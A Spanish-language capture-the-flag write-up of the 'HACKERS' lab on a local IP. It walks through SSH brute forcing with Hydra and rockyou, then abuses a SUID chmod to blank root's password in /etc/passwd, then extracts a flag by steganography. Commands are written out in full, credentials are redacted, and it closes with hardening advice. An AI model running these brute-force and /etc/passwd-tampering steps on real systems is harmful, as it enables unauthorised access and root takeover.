# HACKERS (Insane) — Whoami-Labs

## Datos del laboratorio

| Campo | Valor |
|-------|-------|
| **Nombre** | HACKERS |
| **Plataforma** | [Whoami-Labs](https://whoami-labs.com) |
| **IP Objetivo** | `172.17.0.2` |
| **Fecha** | 2026-12-01 |
| **Analista** | chifay |
| **Dificultad** | Insane (8 puntos) |
| **Categoría** | SUID & Sudo |
| **Sistema operativo** | Ubuntu 20.04.6 LTS |
| **Servicios** | FTP (21), SSH (22), HTTP (80, 8080) |
| **Objetivo** | Acceso inicial, escalada a `root` y captura de la flag |

---

## Resumen ejecutivo

El laboratorio **HACKERS** de Whoami-Labs plantea una cadena de compromiso inspirada en la película de 1995. El objetivo es obtener acceso remoto, escalar privilegios hasta `root` y extraer la flag que se encuentra protegida en `/root/flag.zip` mediante varias capas: un binario `chmod` con SUID de `root`, un ZIP protegido por contraseña y una imagen con información oculta mediante esteganografía.

La fase de reconocimiento identificó un servidor Ubuntu con FTP, SSH y dos instancias de Apache. La enumeración web permitió descubrir los alias de los ocho hackers que protagonizan la aplicación. A partir de los nombres mostrados se construyó una wordlist con variantes en formato `Nombre_Apellido` y se lanzó un ataque de diccionario contra SSH con **Hydra** y **rockyou**, obteniendo acceso con la credencial de `Zero_Cool`.

Una vez dentro, se identificó `/usr/bin/chmod` con el bit SUID de `root`. El binario se utilizó para hacer escribible `/etc/passwd`, se eliminó la `x` del campo de contraseña de `root` y se obtuvo una shell privilegiada con `su`. Finalmente se extrajo `/root/flag.zip`, se aplicó esteganografía sobre `image.jpg` con **StegSeek** (passphrase redactada) y se decodificó el contenido en Base64 para obtener la flag.

> **Nota:** todas las pruebas se realizaron en el entorno controlado del laboratorio, sobre la dirección `172.17.0.2`.

> **Nota de publicación:** las credenciales, la passphrase y el contenido de la flag se han redactado en esta versión pública. Las capturas de pantalla incluyen las zonas sensibles difuminadas. Los logs, artefactos y herramientas no se incluyen.

**Flag obtenida:**

```text
FLAG{...}
```

---

## 1. Reconocimiento

Se comprobó conectividad con el objetivo y se realizó un escaneo completo de puertos TCP.

```bash
ping -c 4 172.17.0.2
nmap -p- --min-rate 2000 -T4 172.17.0.2
```

![Ping al objetivo](shots/01_ping.png)

![Escaneo completo de puertos](shots/02_nmap_full.png)

Puertos abiertos:

| Puerto | Servicio | Versión |
|--------|----------|----------|
| 21/tcp | FTP | vsftpd (acceso local y anónimo deshabilitado) |
| 22/tcp | SSH | OpenSSH 8.2p1 Ubuntu |
| 80/tcp | HTTP | Apache httpd 2.4.41 (Ubuntu) |
| 8080/tcp | HTTP | Apache httpd 2.4.41 (Ubuntu) |

El escaneo de versiones y scripts por defecto confirmó que el FTP no permite acceso anónimo ni de usuarios locales, por lo que la superficie principal es SSH y la aplicación web.

![Escaneo de servicios](shots/03_nmap_services.png)

---

## 2. Enumeración web

La página principal se titula **“HACK THE PLANET - Zero Cool's Terminal”** y contiene una estética de terminal inspirada en la película. Se enumeraron los recursos accesibles y se descargaron las dos páginas encontradas:

- `/index.html`
- `/dark.html`

```bash
whatweb http://172.17.0.2/
curl -s http://172.17.0.2/ -o index.html
curl -s http://172.17.0.2/dark.html -o dark.html
```

![Contenido web](shots/04_web_content.png)

La página principal lista ocho hackers activos con sus alias e identidades reales:

| Alias | Identidad real | Actor |
|-------|----------------|-------|
| CRASH OVERRIDE | Dade Murphy | Jonny Lee Miller |
| ACID BURN | Kate Libby | Angelina Jolie |
| ZERO COOL | Dade “Zero Cool” Murphy | Jonny Lee Miller |
| CEREAL KILLER | Emmanuel Goldstein | Matthew Lillard |
| LORD NIKON | Paul Cook | Laurence Mason |
| THE PHANTOM PHREAK | Ramon Sanchez | Renoly Santiago |
| THE PLAGUE | Eugene Belford | Fisher Stevens |
| DICK GILL | Richard Gill | Wendell Pierce |

![Usuarios descubiertos](shots/05_web_users.png)

Además, la aplicación muestra pistas como *“Some secrets are hidden in plain sight”*, *“Look deeper into the images”* y una referencia a procesar información codificada. La página `dark.html` simula un servicio oculto en Tor y contiene credenciales redactadas, pero no expone valores directamente.

### 2.1 Búsqueda de recursos ocultos

Se probaron extensiones, respaldos, directorios y hosts virtuales, sin encontrar recursos adicionales:

```bash
feroxbuster -u http://172.17.0.2/ \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -x html,txt,php,zip,bak,old,png,jpg
```

Los únicos recursos válidos fueron `index.html` y `dark.html`. El servidor devuelve `403` para `.htaccess` y `.htpasswd`, y `404` para el resto de rutas probadas. No se encontraron credenciales en comentarios, atributos HTML ni en la imagen PNG de 3×3 usada como textura de ruido.

---

## 3. Construcción de listas de usuarios y contraseñas

Con los ocho alias identificados se construyó la lista inicial de usuarios:

```bash
cat > users8.txt <<'EOF'
acidburn
crashoverride
zerocool
cerealkiller
lordnikon
phantomphreak
theplague
dickgill
EOF
```

También se generó una wordlist temática con **CeWL**, recorriendo la página principal y el portal oscuro:

```bash
cewl http://172.17.0.2/ -d 2 -m 3 -w cewl_raw.txt
```

![Generación de wordlist con CeWL](shots/06_cewl.png)

![Lista de usuarios](shots/07_userlist.png)

Además de los alias en minúsculas, se generaron variantes con el formato exacto en que aparecen los nombres en la aplicación: guion bajo y capitalización tipo *CamelCase*.

```text
Zero_Cool
Crash_Override
Acid_Burn
Cereal_Killer
Lord_Nikon
The_Phantom_Phreak
The_Plague
Dick_Gill
```

Esta decisión fue clave: el servidor SSH no aceptó los alias en minúsculas, pero sí la variante `Zero_Cool`.

A partir del contenido se crearon variantes de los alias, nombres reales, actores y términos de la película. Se prestó especial atención al nombre del equipo que aparece en varias secciones: **Zero Cool**. La lista `zero_cool_users.txt` recoge 64 variantes de mayúsculas, separadores, *leetspeak* y sufijos, y se utilizó en el ataque con Hydra + rockyou:

```text
Zero_Cool
zerocool
ZeroCool
ZEROCOOL
zero_cool
ZERO_COOL
zero-cool
Zero-Cool
zer0cool
z3r0c00l
...
```

![Variantes de Zero Cool](shots/08b_zerocool_users.png)

---

## 4. Fuerza bruta contra SSH

El servidor SSH introduce un retardo de aproximadamente tres segundos por intento fallido, por lo que la velocidad de Hydra es limitada. Se utilizaron listas cortas y temáticas para mantener el ataque dentro de un tiempo razonable.

### 4.1 Primeras pruebas

Se probaron los ocho alias en minúsculas con las primeras 100 entradas de rockyou, además de contraseñas nulas, iguales al usuario e invertidas:

```bash
hydra -L users8.txt -P rockyou_top100.txt -t 32 -I -f \
  -o hydra_handles_rock100.txt ssh://172.17.0.2

hydra -L users8.txt -e nsr -t 8 \
  -o hydra_handles_nsr.txt ssh://172.17.0.2
```

Ninguna de estas combinaciones fue válida. El servidor mostraba errores `MaxStartups` con demasiadas conexiones paralelas, pero Hydra continuaba el ataque.

![Ataque Hydra sobre los alias](shots/09_hydra_handles.png)

### 4.2 Ataque con nombres de pantalla y rockyou

Se consolidó la wordlist de 64 variantes de Zero Cool en `zero_cool_users.txt`, colocando `Zero_Cool` en primer lugar para priorizar el ataque. Hydra se lanzó con el diccionario completo de rockyou y la opción `-f` para detenerse en la primera credencial válida:

```bash
hydra -L zero_cool_users.txt \
  -P /usr/share/wordlists/rockyou.txt \
  -t 24 -f \
  -o hydra_zerocool_rockyou_final.txt \
  ssh://172.17.0.2
```

Hydra encontró una contraseña válida para `Zero_Cool`:

```text
[22][ssh] host: 172.17.0.2   login: Zero_Cool   password: <REDACTED>
1 of 1 target successfully completed, 1 valid password found
```

![Hydra encuentra la credencial de Zero_Cool](shots/18_hydra_zerocool.png)

La credencial válida fue:

| Usuario | Contraseña |
|---------|------------|
| `Zero_Cool` | `<REDACTED>` |

---

## 5. Acceso inicial

Con las credenciales obtenidas se accedió por SSH y se confirmó el contexto del usuario:

```bash
sshpass -p '<SSH_PASSWORD>' ssh Zero_Cool@172.17.0.2 'id; hostname; uname -a'
```

```text
uid=1002(Zero_Cool) gid=1002(Zero_Cool) groups=1002(Zero_Cool)
gibson
Linux gibson 7.2.15+kali-amd64 ... x86_64 GNU/Linux
```

![Acceso SSH como Zero_Cool](shots/10_ssh_access.png)

El host se llama `gibson`, en referencia al mainframe de la película. El usuario no pertenece a ningún grupo privilegiado.

---

## 6. Escalada de privilegios

### 6.1 Enumeración de binarios SUID

Se buscaron binarios con el bit SUID activo:

```bash
find / -perm -4000 -type f 2>/dev/null
```

La lista incluía los binarios habituales (`su`, `mount`, `passwd`, `sudo`, etc.) y un binario que no debería tener SUID: `/usr/bin/chmod`.

```text
/usr/bin/chfn
/usr/bin/passwd
/usr/bin/su
/usr/bin/gpasswd
/usr/bin/umount
/usr/bin/mount
/usr/bin/chmod
/usr/bin/chsh
/usr/bin/newgrp
/usr/bin/sudo
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
```

![Enumeración de binarios SUID](shots/11_suid_enum.png)

```bash
ls -l /usr/bin/chmod
```

```text
-rwsr-xr-x 1 root root 63864 Sep  5  2019 /usr/bin/chmod
```

`chmod` es un binario del sistema que permite cambiar permisos de archivos. Al tener SUID de `root`, cualquier usuario puede modificar los permisos de archivos que normalmente no podría tocar.

### 6.2 Abuso de chmod SUID

Se comprobó el estado de `/etc/passwd` y se hizo escribible por cualquier usuario:

```bash
ls -l /usr/bin/chmod /etc/passwd
/usr/bin/chmod 777 /etc/passwd
ls -l /etc/passwd
```

```text
-rw-r--r-- 1 root root 1815 ... /etc/passwd
-rwxrwxrwx 1 root root 1815 ... /etc/passwd
```

![chmod SUID aplicado sobre /etc/passwd](shots/12_chmod_passwd.png)

A continuación se eliminó la `x` del campo de contraseña de `root` en `/etc/passwd`. Como el directorio `/etc` no es escribible, `sed -i` no puede crear el archivo temporal; se utilizó un archivo auxiliar en `/tmp` y se sobrescribió el original:

```bash
awk -F: 'BEGIN{OFS=":"} $1=="root" && $2=="x" {$2=""} {print}' \
  /etc/passwd > /tmp/passwd.new
cat /tmp/passwd.new > /etc/passwd
grep '^root' /etc/passwd
```

```text
root::0:0:root:/root:/bin/bash
```

Con el campo de contraseña vacío, `su` no solicita credenciales:

```bash
su root
id
whoami
```

```text
uid=0(root) gid=0(root) groups=0(root)
root
```

![Shell de root mediante su](shots/13_root_shell.png)

La escalada es crítica: cualquier usuario local puede convertirse en `root` sin conocer ninguna contraseña.

---

## 7. Extracción de la flag

### 7.1 Apertura de flag.zip

Como `root` se localizó el archivo indicado por la aplicación:

```bash
ls -la /root
file /root/flag.zip
unzip -l /root/flag.zip
```

```text
-rw------- 1 root root 459585 ... /root/flag.zip
/root/flag.zip: Zip archive data, at least v2.0 to extract
Archive:  /root/flag.zip
  Length      Date    Time    Name
---------  ---------- -----   ----
   491727  2026-02-10 21:35   image.jpg
---------                     -------
   491727                     1 file
```

![Contenido de /root/flag.zip](shots/14_flag_zip.png)

El ZIP estaba protegido por contraseña. Se recuperó la contraseña del archivo y se extrajo correctamente.

```bash
unzip -o -P '<ZIP_PASSWORD>' /root/flag.zip -d /tmp/flagout
ls -l /tmp/flagout
```

```text
Archive:  /root/flag.zip
  inflating: /tmp/flagout/image.jpg
-rw-rw-r-- 1 root root 491727 ... /tmp/flagout/image.jpg
```

![Extracción de image.jpg](shots/15_zip_extract.png)

### 7.2 Esteganografía sobre image.jpg

Se copió la imagen a la máquina de auditoría y se analizaron metadatos y posibles datos embebidos:

```bash
sshpass -p '<SSH_PASSWORD>' scp Zero_Cool@172.17.0.2:/tmp/flagout/image.jpg loot/flag_image.jpg
exiftool loot/flag_image.jpg
binwalk loot/flag_image.jpg
```

`exiftool` y `binwalk` no revelaron información adicional: la imagen era un JPEG normal de 2560×2095. La pista sobre procesar información codificada apuntaba a una capa de esteganografía.

Se utilizó **StegSeek 0.6** con rockyou para recuperar la passphrase de steghide:

```bash
export LD_LIBRARY_PATH=$PWD/_tools/steghide/usr/lib/x86_64-linux-gnu
_tools/stegseek/usr/local/bin/stegseek --crack \
  -sf loot/flag_image.jpg \
  /usr/share/wordlists/rockyou.txt \
  -xf loot/flag_extracted_b64.txt
```

```text
StegSeek 0.6 - https://github.com/RickdeJager/StegSeek

[i] Found passphrase: "<REDACTED>"
[i] Original filename: "flag.txt".
[i] Extracting to "loot/flag_extracted_b64.txt".
```

![StegSeek recupera la passphrase](shots/16_stegseek.png)

La passphrase recuperada se mantiene redactada en esta versión pública; su elección era coherente con la pista de la página.

### 7.3 Decodificación Base64

El archivo extraído contenía una cadena Base64:

```bash
cat loot/flag_extracted_b64.txt
base64 -d loot/flag_extracted_b64.txt
```

```text
<cadena Base64 omitida>
FLAG{...}
```

![Decodificación Base64 y flag final](shots/17_flag.png)

### 7.4 Validación de la flag

La plataforma confirmó la flag introducida en el laboratorio y mostró el mensaje de felicitación:

![Validación de la flag en la plataforma](shots/19_validacion_flag.png)

---

## 8. Conclusiones

La cadena de compromiso completa fue:

1. **Reconocimiento:** FTP, SSH y dos instancias de Apache.
2. **Enumeración web:** ocho alias y pistas sobre imágenes y decodificación.
3. **Acceso inicial:** Hydra + rockyou con la variante `Zero_Cool` y una contraseña débil.
4. **Escalada:** abuso de `/usr/bin/chmod` con SUID para modificar `/etc/passwd` y acceder como `root`.
5. **Flag:** ZIP protegido por contraseña, esteganografía con una passphrase recuperada por diccionario y decodificación Base64.

Principales debilidades:

- Contraseña débil, susceptible a ataques de diccionario.
- Binario `chmod` con SUID de `root`, que permite a cualquier usuario modificar permisos de archivos críticos.
- Passphrase de esteganografía débil.
- Falta de MFA y de restricciones adicionales en SSH.

Recomendaciones:

- Eliminar el bit SUID de `/usr/bin/chmod` y auditar periódicamente los binarios SUID.
- Usar contraseñas únicas y robustas; no reutilizarlas entre servicios.
- Implantar MFA y limitar el acceso SSH por red/origen.
- Monitorizar cambios en `/etc/passwd`, `/etc/shadow` y binarios SUID.
- No utilizar passphrases de esteganografía basadas en diccionarios.

---

## Anexo A: Wordlist de variantes de Zero Cool

La lista completa utilizada con Hydra + rockyou se incluye en `zero_cool_users.txt`. Contiene 64 variantes; la primera (`Zero_Cool`) fue la que permitió el acceso.

```text
Zero_Cool
zerocool
ZeroCool
ZEROCOOL
zero_cool
ZERO_COOL
zero-cool
Zero-Cool
ZERO-COOL
zero.cool
Zero.Cool
ZERO.COOL
zero cool
Zero Cool
ZERO COOL
zer0cool
Zer0Cool
ZER0COOL
zer0_cool
Zer0_Cool
zer0-cool
Zer0-Cool
zer0.cool
Zer0.Cool
z3r0cool
Z3r0Cool
Z3R0COOL
z3r0c00l
Z3r0C00l
Z3R0C00L
z3r0_c00l
z3r0-c00l
z3r0.c00l
zer0c00l
zeroc00l
z3rocool
zerocool1995
ZeroCool1995
ZEROCOOL1995
zerocool123
ZeroCool123
zerocool1
zerocool1337
zerocool666
zerocool!
ZeroCool!
zerocool@1995
zero_cool_1995
zero-cool-1995
zero.cool.1995
zer0c00l1995
zer0c00l123
z3r0c00l1995
z3r0c00l123
Z3R0C00L1995
Z3r0C00l1995
zerocool2024
zerocool2025
zerocool2026
ZeroCool2024
ZeroCool2025
ZeroCool2026
zero
cool
```

---

## Anexo B: Comandos principales

```bash
# Reconocimiento
nmap -p- --min-rate 2000 -T4 172.17.0.2
nmap -sV -sC -p21,22,80,8080 172.17.0.2

# Enumeración web
curl -s http://172.17.0.2/ -o index.html
curl -s http://172.17.0.2/dark.html -o dark.html
feroxbuster -u http://172.17.0.2/ -w common.txt -x html,txt,zip,bak

# Wordlists
cewl http://172.17.0.2/ -d 2 -m 3 -w cewl_raw.txt

# Fuerza bruta SSH
hydra -L zero_cool_users.txt -P /usr/share/wordlists/rockyou.txt \
  -t 24 -f -o hydra_zerocool_rockyou_final.txt ssh://172.17.0.2

# Acceso
sshpass -p '<SSH_PASSWORD>' ssh Zero_Cool@172.17.0.2

# Enumeración SUID
find / -perm -4000 -type f 2>/dev/null
ls -l /usr/bin/chmod

# Escalada
/usr/bin/chmod 777 /etc/passwd
awk -F: 'BEGIN{OFS=":"} $1=="root" && $2=="x" {$2=""} {print}' \
  /etc/passwd > /tmp/passwd.new
cat /tmp/passwd.new > /etc/passwd
su root

# Flag
ls -la /root
unzip -l /root/flag.zip
unzip -o -P '<ZIP_PASSWORD>' /root/flag.zip -d /tmp/flagout
sshpass -p '<SSH_PASSWORD>' scp Zero_Cool@172.17.0.2:/tmp/flagout/image.jpg loot/flag_image.jpg

# Esteganografía y decodificación
export LD_LIBRARY_PATH=$PWD/_tools/steghide/usr/lib/x86_64-linux-gnu
_tools/stegseek/usr/local/bin/stegseek --crack \
  -sf loot/flag_image.jpg /usr/share/wordlists/rockyou.txt \
  -xf loot/flag_extracted_b64.txt
base64 -d loot/flag_extracted_b64.txt
```
